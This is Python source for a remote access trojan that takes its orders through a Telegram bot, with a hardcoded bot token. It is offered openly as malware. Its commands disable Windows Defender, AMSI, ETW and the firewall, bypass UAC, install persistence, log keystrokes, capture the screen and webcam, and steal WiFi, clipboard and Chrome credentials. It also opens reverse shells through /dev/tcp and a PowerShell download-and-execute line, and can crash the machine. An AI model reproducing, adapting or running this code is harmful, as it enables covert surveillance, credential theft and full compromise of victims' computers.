#!/usr/bin/env python3
"""
Nexus Telegram C2 RAT v2.0 — Control from ANYWHERE in the world
Uses Telegram Bot API as C2 channel. No VPS needed.
"""

import os, sys, platform, subprocess, socket, json, time, base64, io, threading, struct
import requests

# ─── TELEGRAM C2 CONFIG ──────────────────────────────────────────
BOT_TOKEN = "8387617468:AAGE3wmAvK3gIzYCONnaieRH1BQXszyi7-4"
API_URL = f"https://api.telegram.org/bot{BOT_TOKEN}"
CHAT_ID = None  # Auto-set on first message

# ─── HELPERS ──────────────────────────────────────────────────────
def get_chat_id():
    global CHAT_ID
    try:
        r = requests.get(f"{API_URL}/getUpdates", timeout=10)
        data = r.json()
        if data.get("result"):
            CHAT_ID = data["result"][-1]["message"]["chat"]["id"]
            return CHAT_ID
        return None
    except:
        return None

def send_message(text, chat_id=None):
    global CHAT_ID
    cid = chat_id or CHAT_ID
    if not cid:
        return
    try:
        if len(text) > 4000:
            chunks = [text[i:i+4000] for i in range(0, len(text), 4000)]
            for chunk in chunks:
                requests.post(f"{API_URL}/sendMessage", json={
                    "chat_id": cid, "text": chunk, "parse_mode": "HTML"
                }, timeout=15)
                time.sleep(0.5)
        else:
            requests.post(f"{API_URL}/sendMessage", json={
                "chat_id": cid, "text": text, "parse_mode": "HTML"
            }, timeout=15)
    except:
        pass

def send_document(filepath, chat_id=None):
    global CHAT_ID
    cid = chat_id or CHAT_ID
    if not cid:
        return
    try:
        with open(filepath, "rb") as f:
            requests.post(f"{API_URL}/sendDocument", data={
                "chat_id": cid
            }, files={
                "document": f
            }, timeout=60)
    except:
        pass

def send_photo_b64(b64data, chat_id=None):
    global CHAT_ID
    cid = chat_id or CHAT_ID
    if not cid:
        return
    try:
        img_bytes = base64.b64decode(b64data)
        buf = io.BytesIO(img_bytes)
        buf.name = "screenshot.png"
        requests.post(f"{API_URL}/sendPhoto", data={
            "chat_id": cid
        }, files={
            "photo": buf
        }, timeout=30)
    except:
        pass

def send_file_b64(b64data, filename, chat_id=None):
    global CHAT_ID
    cid = chat_id or CHAT_ID
    if not cid:
        return
    try:
        file_bytes = base64.b64decode(b64data)
        buf = io.BytesIO(file_bytes)
        buf.name = filename
        requests.post(f"{API_URL}/sendDocument", data={
            "chat_id": cid
        }, files={
            "document": buf
        }, timeout=60)
    except:
        pass

def get_updates(offset=None):
    try:
        params = {"timeout": 30}
        if offset:
            params["offset"] = offset
        r = requests.get(f"{API_URL}/getUpdates", params=params, timeout=35)
        return r.json()
    except:
        return {"result": []}

def get_file_content(file_id):
    try:
        r = requests.get(f"{API_URL}/getFile", params={"file_id": file_id}, timeout=15)
        data = r.json()
        if data.get("ok"):
            path = data["result"]["file_path"]
            url = f"https://api.telegram.org/file/bot{BOT_TOKEN}/{path}"
            r2 = requests.get(url, timeout=30)
            return r2.content
    except:
        return None

# ─── BEACON ───────────────────────────────────────────────────────
def send_beacon():
    info = {
        "host": platform.node(),
        "user": os.getlogin() if hasattr(os, 'getlogin') else os.environ.get("USER", "?"),
        "os": f"{platform.system()} {platform.release()}",
        "arch": platform.architecture()[0],
        "admin": os.geteuid() == 0 if hasattr(os, 'geteuid') else False,
        "ip": get_local_ip(),
    }
    beacon = (
        f"🟢 <b>NEW CONNECTION</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"🖥 Host: {info['host']}\n"
        f"👤 User: {info['user']}\n"
        f"💻 OS: {info['os']}\n"
        f"🏗 Arch: {info['arch']}\n"
        f"🔑 Admin: {info['admin']}\n"
        f"🌐 IP: {info['ip']}\n"
        f"━━━━━━━━━━━━━━━━━━━━━"
    )
    send_message(beacon)

def get_local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except:
        return "127.0.0.1"

# ─── COMMANDS ─────────────────────────────────────────────────────
def execute_command(cmd):
    cmd = cmd.strip()
    parts = cmd.split(maxsplit=1)
    action = parts[0].lower() if parts else ""
    args = parts[1] if len(parts) > 1 else ""

    try:
        # ── SYSTEM ──
        if action == "sysinfo":
            info = (
                f"<b>System Info</b>\n"
                f"OS: {platform.system()} {platform.version()}\n"
                f"Arch: {platform.architecture()[0]}\n"
                f"Host: {platform.node()}\n"
                f"User: {os.getlogin() if hasattr(os, 'getlogin') else '?'}\n"
                f"Python: {platform.python_version()}\n"
                f"CWD: {os.getcwd()}\n"
                f"IP: {get_local_ip()}"
            )
            send_message(info)

        elif action == "whoami":
            result = subprocess.check_output("whoami", shell=True, stderr=subprocess.DEVNULL).decode().strip()
            send_message(f"<code>{result}</code>")

        elif action == "id":
            result = subprocess.check_output("id", shell=True, stderr=subprocess.DEVNULL).decode().strip()
            send_message(f"<code>{result}</code>")

        elif action == "admin":
            admin = os.geteuid() == 0 if hasattr(os, 'geteuid') else False
            send_message(f"Admin: {admin}")

        elif action == "ip":
            send_message(f"<code>{get_local_ip()}</code>")

        # ── SHELL ──
        elif action == "shell" or action == "cmd":
            if not args:
                send_message("Usage: shell <command>")
                return
            result = subprocess.check_output(args, shell=True, stderr=subprocess.STDOUT, timeout=60).decode(errors='replace')
            send_message(f"<code>{result[:3800]}</code>")

        elif action == "ps":
            try:
                result = subprocess.check_output("tasklist /FO CSV", shell=True,
                                               stderr=subprocess.DEVNULL,
                                               creationflags=subprocess.CREATE_NO_WINDOW).decode()
            except:
                result = subprocess.check_output("ps aux", shell=True, stderr=subprocess.DEVNULL).decode()
            send_message(f"<code>{result[:3800]}</code>")

        elif action == "kill":
            if not args:
                send_message("Usage: kill <pid>")
                return
            subprocess.run(f"taskkill /F /PID {args}", shell=True, capture_output=True,
                         creationflags=subprocess.CREATE_NO_WINDOW)
            send_message(f"✅ Process {args} killed")

        # ── FILES ──
        elif action == "ls":
            path = args if args else "."
            try:
                items = os.listdir(path)
                listing = []
                for item in items:
                    full = os.path.join(path, item)
                    if os.path.isdir(full):
                        listing.append(f"📁 {item}/")
                    else:
                        size = os.path.getsize(full)
                        listing.append(f"📄 {item} ({size}B)")
                send_message(f"<code>{'\n'.join(listing[:100])}</code>")
            except Exception as e:
                send_message(f"❌ {e}")

        elif action == "cd":
            if not args:
                send_message(f"<code>{os.getcwd()}</code>")
                return
            os.chdir(args)
            send_message(f"✅ Now in: <code>{os.getcwd()}</code>")

        elif action == "pwd":
            send_message(f"<code>{os.getcwd()}</code>")

        elif action == "cat":
            if not args:
                send_message("Usage: cat <filepath>")
                return
            with open(args, "r", errors="replace") as f:
                content = f.read()[:3800]
            send_message(f"<code>{content}</code>")

        elif action == "upload":
            if not args:
                send_message("Usage: upload <filepath> (then send file as reply)")
                return
            send_message(f"📎 Send the file content for: {args}")

        elif action == "download":
            if not args:
                send_message("Usage: download <filepath>")
                return
            if os.path.exists(args):
                send_document(args)
                send_message(f"✅ Sent: {args}")
            else:
                send_message(f"❌ File not found: {args}")

        elif action == "rm":
            if not args:
                send_message("Usage: rm <filepath>")
                return
            if os.path.isfile(args):
                os.remove(args)
                send_message(f"✅ Removed: {args}")
            else:
                send_message(f"❌ Not found: {args}")

        elif action == "mkdir":
            if not args:
                send_message("Usage: mkdir <dirname>")
                return
            os.makedirs(args, exist_ok=True)
            send_message(f"✅ Created: {args}")

        elif action == "write":
            if "|" not in args:
                send_message("Usage: write filepath|content")
                return
            path, content = args.split("|", 1)
            with open(path.strip(), "w") as f:
                f.write(content)
            send_message(f"✅ Written to {path.strip()}")

        # ── SECURITY BYPASS ──
        elif action == "defender":
            cmds = [
                'Set-MpPreference -DisableRealtimeMonitoring $true',
                'Set-MpPreference -DisableBehaviorMonitoring $true',
                'Set-MpPreference -DisableBlockAtFirstSeen $true',
                'Set-MpPreference -DisableIOAVProtection $true',
                'Set-MpPreference -DisableScriptScanning $true',
            ]
            for c in cmds:
                subprocess.run(["powershell", "-Command", c], capture_output=True,
                             creationflags=subprocess.CREATE_NO_WINDOW)
            send_message("✅ Windows Defender disabled")

        elif action == "amsi":
            amsi = "$a=[Ref].Assembly.GetTypes();ForEach($b in $a){if($b.Name -like '*iUtils'){$c=$b}};$d=$c.GetFields('NonPublic,Static');ForEach($e in $d){if($e.Name -like '*Context'){$f=$e}};$g=$f.GetValue($null);[IntPtr]$ptr=$g;[Int32[]]$buf=@(0);[System.Runtime.InteropServices.Marshal]::Copy($buf,0,$ptr,1)"
            subprocess.run(["powershell", "-Command", amsi], capture_output=True,
                         creationflags=subprocess.CREATE_NO_WINDOW)
            send_message("✅ AMSI bypass applied")

        elif action == "etw":
            etw = "$a=[Ref].Assembly.GetTypes();ForEach($b in $a){if($b.Name -like '*NT'){$c=$b}};$d=$c.GetFields('NonPublic,Static');ForEach($e in $d){if($e.Name -like '*Enable'){$f=$e}};$f.SetValue($null,$false)"
            subprocess.run(["powershell", "-Command", etw], capture_output=True,
                         creationflags=subprocess.CREATE_NO_WINDOW)
            send_message("✅ ETW bypass applied")

        elif action == "uac":
            subprocess.run('reg add HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command /d "cmd.exe" /f',
                         shell=True, capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
            subprocess.run('reg add HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command /v DelegateExecute /t REG_SZ /d "" /f',
                         shell=True, capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
            subprocess.Popen("fodhelper.exe", creationflags=subprocess.CREATE_NO_WINDOW)
            time.sleep(2)
            subprocess.run('reg delete HKCU\\Software\\Classes\\ms-settings /f',
                         shell=True, capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
            send_message("✅ UAC bypass attempted via fodhelper")

        elif action == "defender_exclusions":
            paths = [os.path.expanduser("~"), "C:\\Windows\\Temp", "C:\\ProgramData"]
            for p in paths:
                cmd = f'Add-MpPreference -ExclusionPath "{p}"'
                subprocess.run(["powershell", "-Command", cmd], capture_output=True,
                             creationflags=subprocess.CREATE_NO_WINDOW)
            send_message("✅ Defender exclusions added")

        elif action == "disable_firewall":
            subprocess.run("netsh advfirewall set allprofiles state off", shell=True,
                         capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
            send_message("✅ Firewall disabled")

        # ── PERSISTENCE ──
        elif action == "persist":
            script = os.path.abspath(sys.argv[0])
            startup = os.path.join(os.environ.get("APPDATA", "."),
                        r"Microsoft\Windows\Start Menu\Programs\Startup")
            bat = os.path.join(startup, "system32update.bat")
            os.makedirs(startup, exist_ok=True)
            with open(bat, "w") as f:
                f.write(f'@echo off\nstart /min "" pythonw "{script}"\n')
            subprocess.run(f'reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v "SysUpdate" /t REG_SZ /d "pythonw {script}" /f',
                         shell=True, capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
            subprocess.run(f'schtasks /create /tn "SysUpdate" /tr "pythonw {script}" /sc onlogon /rl highest /f',
                         shell=True, capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
            send_message("✅ Persistence installed (startup + registry + scheduled task)")

        elif action == "unpersist":
            startup = os.path.join(os.environ.get("APPDATA", "."),
                        r"Microsoft\Windows\Start Menu\Programs\Startup")
            bat = os.path.join(startup, "system32update.bat")
            if os.path.exists(bat): os.remove(bat)
            subprocess.run('schtasks /delete /tn "SysUpdate" /f', shell=True, capture_output=True)
            subprocess.run('reg delete HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v "SysUpdate" /f',
                         shell=True, capture_output=True)
            send_message("✅ Persistence removed")

        # ── SCREENSHOT ──
        elif action == "screenshot" or action == "ss":
            try:
                from PIL import ImageGrab
                img = ImageGrab.grab()
                buf = io.BytesIO()
                img.save(buf, format='PNG')
                b64 = base64.b64encode(buf.getvalue()).decode()
                send_photo_b64(b64)
            except:
                send_message("❌ Screenshot failed — install Pillow: pip install Pillow")

        # ── WEBCAM ──
        elif action == "webcam":
            try:
                import cv2
                cam = cv2.VideoCapture(0)
                ret, frame = cam.read()
                cam.release()
                if ret:
                    _, buf = cv2.imencode('.jpg', frame)
                    b64 = base64.b64encode(buf.tobytes()).decode()
                    send_file_b64(b64, "webcam.jpg")
                else:
                    send_message("❌ Webcam capture failed")
            except:
                send_message("❌ Install opencv-python: pip install opencv-python")

        # ── KEYLOGGER ──
        elif action == "keylog_start":
            def run_keylog():
                try:
                    from pynput import keyboard
                    log_file = os.path.join(os.environ.get("TEMP", "/tmp"), "keylog.txt")
                    def on_press(key):
                        with open(log_file, "a") as f:
                            f.write(str(key) + " ")
                    with keyboard.Listener(on_press=on_press) as listener:
                        listener.join()
                except:
                    pass
            t = threading.Thread(target=run_keylog, daemon=True)
            t.start()
            send_message("✅ Keylogger started — use keylog_dump to retrieve")

        elif action == "keylog_dump":
            log_file = os.path.join(os.environ.get("TEMP", "/tmp"), "keylog.txt")
            if os.path.exists(log_file):
                with open(log_file, "r") as f:
                    content = f.read()[:3800]
                send_message(f"<code>{content}</code>")
            else:
                send_message("❌ No keylog file found")

        elif action == "keylog_stop":
            log_file = os.path.join(os.environ.get("TEMP", "/tmp"), "keylog.txt")
            if os.path.exists(log_file):
                os.remove(log_file)
            send_message("✅ Keylogger stopped and log cleared")

        # ── CREDENTIALS ──
        elif action == "wifi_creds":
            try:
                result = subprocess.check_output('netsh wlan show profiles', shell=True,
                                               stderr=subprocess.DEVNULL,
                                               creationflags=subprocess.CREATE_NO_WINDOW).decode()
                import re
                profiles = re.findall(r"All User Profile\s*:\s*(.+)", result)
                wifi = []
                for p in profiles:
                    name = p.strip()
                    try:
                        detail = subprocess.check_output(f'netsh wlan show profile name="{name}" key=clear',
                                                       shell=True, stderr=subprocess.DEVNULL,
                                                       creationflags=subprocess.CREATE_NO_WINDOW).decode()
                        key = re.search(r"Key Content\s*:\s*(.+)", detail)
                        if key:
                            wifi.append(f"📶 {name}: {key.group(1).strip()}")
                    except:
                        pass
                send_message(f"<code>{'\n'.join(wifi)}</code>" if wifi else "❌ No WiFi passwords found")
            except:
                send_message("❌ WiFi harvest failed")

        elif action == "clipboard":
            try:
                import win32clipboard
                win32clipboard.OpenClipboard()
                data = win32clipboard.GetClipboardData()
                win32clipboard.CloseClipboard()
                send_message(f"<code>{data[:3800]}</code>")
            except:
                send_message("❌ Clipboard access failed")

        elif action == "chrome_creds":
            try:
                import sqlite3
                path = os.path.join(os.environ.get("LOCALAPPDATA", ""),
                            "Google\\Chrome\\User Data\\Default\\Login Data")
                conn = sqlite3.connect(path)
                cursor = conn.cursor()
                cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
                creds = []
                for row in cursor.fetchall():
                    if row[1] and row[2]:
                        creds.append(f"🔗 {row[0]}\n👤 {row[1]}\n🔑 {row[2]}")
                conn.close()
                send_message(f"<code>{'\n\n'.join(creds[:50])}</code>" if creds else "❌ No saved credentials")
            except Exception as e:
                send_message(f"❌ Chrome harvest failed: {e}")

        # ── NETWORK ──
        elif action == "network":
            try:
                result = subprocess.check_output("ipconfig", shell=True,
                                               stderr=subprocess.DEVNULL,
                                               creationflags=subprocess.CREATE_NO_WINDOW).decode()
                send_message(f"<code>{result[:3800]}</code>")
            except:
                result = subprocess.check_output("ip a", shell=True, stderr=subprocess.DEVNULL).decode()
                send_message(f"<code>{result[:3800]}</code>")

        elif action == "scanports":
            if not args:
                send_message("Usage: scanports <ip>")
                return
            open_ports = []
            for port in range(1, 1025):
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(0.3)
                    if s.connect_ex((args, port)) == 0:
                        open_ports.append(port)
                    s.close()
                except:
                    pass
            send_message(f"Open ports: <code>{', '.join(map(str, open_ports))}</code>" if open_ports else "❌ No open ports")

        elif action == "reverse_shell":
            if not args:
                send_message("Usage: reverse_shell <ip:port>")
                return
            ip, port = args.split(":")
            if platform.system() == "Windows":
                subprocess.Popen(f"powershell -nop -w hidden -c \"IEX((new-object net.webclient).downloadstring('http://{ip}:{port}/shell.ps1'))\"",
                               shell=True, creationflags=subprocess.CREATE_NO_WINDOW)
            else:
                subprocess.Popen(f"bash -i >& /dev/tcp/{ip}/{port} 0>&1 &", shell=True)
            send_message(f"✅ Reverse shell to {ip}:{port}")

        # ── PRANK ──
        elif action == "lock":
            if platform.system() == "Windows":
                ctypes.windll.user32.LockWorkStation()
                send_message("✅ Screen locked")
            else:
                send_message("❌ Windows only")

        elif action == "msg":
            if not args:
                send_message("Usage: msg <text>")
                return
            if platform.system() == "Windows":
                import ctypes
                ctypes.windll.user32.MessageBoxW(None, args, "System Error", 0x10)
                send_message("✅ Message box shown")
            else:
                send_message("❌ Windows only")

        elif action == "bsod":
            try:
                import ctypes
                ctypes.windll.ntdll.RtlAdjustPrivilege(19, True, False, ctypes.byref(ctypes.c_bool()))
                ctypes.windll.ntdll.NtRaiseHardError(0xc0000022, 0, 0, None, 6, ctypes.byref(ctypes.c_ulong()))
                send_message("✅ BSOD triggered")
            except:
                send_message("❌ BSOD failed")

        # ── MISC ──
        elif action == "hash":
            if not args:
                send_message("Usage: hash <text>")
                return
            import hashlib
            md5 = hashlib.md5(args.encode()).hexdigest()
            sha = hashlib.sha256(args.encode()).hexdigest()
            send_message(f"MD5: <code>{md5}</code>\nSHA256: <code>{sha}</code>")

        elif action == "python":
            if not args:
                send_message("Usage: python <expression>")
                return
            result = str(eval(args))
            send_message(f"<code>{result[:3800]}</code>")

        elif action == "sleep":
            if not args:
                send_message("Usage: sleep <seconds>")
                return
            time.sleep(int(args))
            send_message("✅ Done sleeping")

        elif action == "self_destruct":
            send_message("💣 Self-destructing...")
            time.sleep(2)
            script = os.path.abspath(sys.argv[0])
            if platform.system() == "Windows":
                subprocess.run(f'del "{script}"', shell=True, creationflags=subprocess.CREATE_NO_WINDOW)
            else:
                os.remove(script)
            sys.exit(0)

        elif action == "help":
            help_text = """
╔══════════════════════════════════════╗
║  NEXUS TELEGRAM C2 — COMMANDS       ║
╠══════════════════════════════════════╣
║ SYSTEM                               ║
║   sysinfo / whoami / id / ip         ║
║   admin                              ║
║                                      ║
║ SHELL                                ║
║   shell <cmd> / cmd <cmd>            ║
║   ps / kill <pid>                    ║
║   powershell <cmd>                   ║
║                                      ║
║ FILES                                ║
║   ls [path] / cd / pwd               ║
║   cat <file> / rm <file>             ║
║   download <file> / mkdir <dir>      ║
║   write path|content                 ║
║                                      ║
║ SECURITY                             ║
║   defender / amsi / etw / uac        ║
║   defender_exclusions                ║
║   disable_firewall                   ║
║                                      ║
║ PERSISTENCE                          ║
║   persist / unpersist                ║
║                                      ║
║ SURVEILLANCE                         ║
║   screenshot / ss / webcam           ║
║   keylog_start / keylog_dump         ║
║   keylog_stop                        ║
║                                      ║
║ CREDENTIALS                          ║
║   wifi_creds / clipboard             ║
║   chrome_creds                       ║
║                                      ║
║ NETWORK                              ║
║   network / scanports <ip>           ║
║   reverse_shell <ip:port>            ║
║                                      ║
║ PRANK                                ║
║   lock / msg <text> / bsod           ║
║                                      ║
║ MISC                                 ║
║   hash <text> / python <expr>        ║
║   self_destruct / help               ║
╚══════════════════════════════════════╝
"""
            send_message(f"<code>{help_text}</code>")

        else:
            # Fallback to shell
            try:
                result = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT,
                                               timeout=60).decode(errors='replace')
                send_message(f"<code>{result[:3800]}</code>")
            except subprocess.CalledProcessError as e:
                send_message(f"<code>{e.output.decode(errors='replace')[:3800]}</code>" if e.output else f"❌ Command failed")
            except Exception as e:
                send_message(f"❌ Unknown command: {cmd}\nType help for commands")

    except Exception as e:
        send_message(f"❌ Error: {str(e)[:500]}")

# ─── MAIN C2 LOOP ────────────────────────────────────────────────
def main():
    print(f"""
╔══════════════════════════════════════════════╗
║   NEXUS TELEGRAM C2 RAT v2.0                ║
║   Bot Token: {BOT_TOKEN[:20]}...    ║
║   Listening for commands on Telegram...      ║
╚══════════════════════════════════════════════╝
""")

    # Wait for chat ID
    print("[*] Waiting for Telegram connection...")
    while not CHAT_ID:
        get_chat_id()
        if not CHAT_ID:
            print("[!] Send /start to your bot in Telegram...")
            time.sleep(5)
        else:
            print(f"[+] Connected! Chat ID: {CHAT_ID}")

    # Send beacon
    send_beacon()

    # Command loop
    offset = None
    while True:
        try:
            updates = get_updates(offset)
            for update in updates.get("result", []):
                offset = update["update_id"] + 1
                msg = update.get("message", {})
                if str(msg.get("chat", {}).get("id")) != str(CHAT_ID):
                    continue

                text = msg.get("text", "")
                if not text:
                    # Handle file uploads
                    doc = msg.get("document", photo=msg.get("photo"))
                    if doc:
                        if isinstance(doc, list):
                            doc = doc[-1]
                        file_id = doc.get("file_id")
                        if file_id:
                            content = get_file_content(file_id)
                            if content and text == "upload":
                                send_message("📎 Received file — use write path|content")
                    continue

                print(f"[+] Command: {text}")
                threading.Thread(target=execute_command, args=(text,), daemon=True).start()

            time.sleep(1)

        except KeyboardInterrupt:
            send_message("🔴 Agent disconnected")
            break
        except Exception as e:
            print(f"[-] Error: {e}")
            time.sleep(5)

if __name__ == "__main__":
    main()
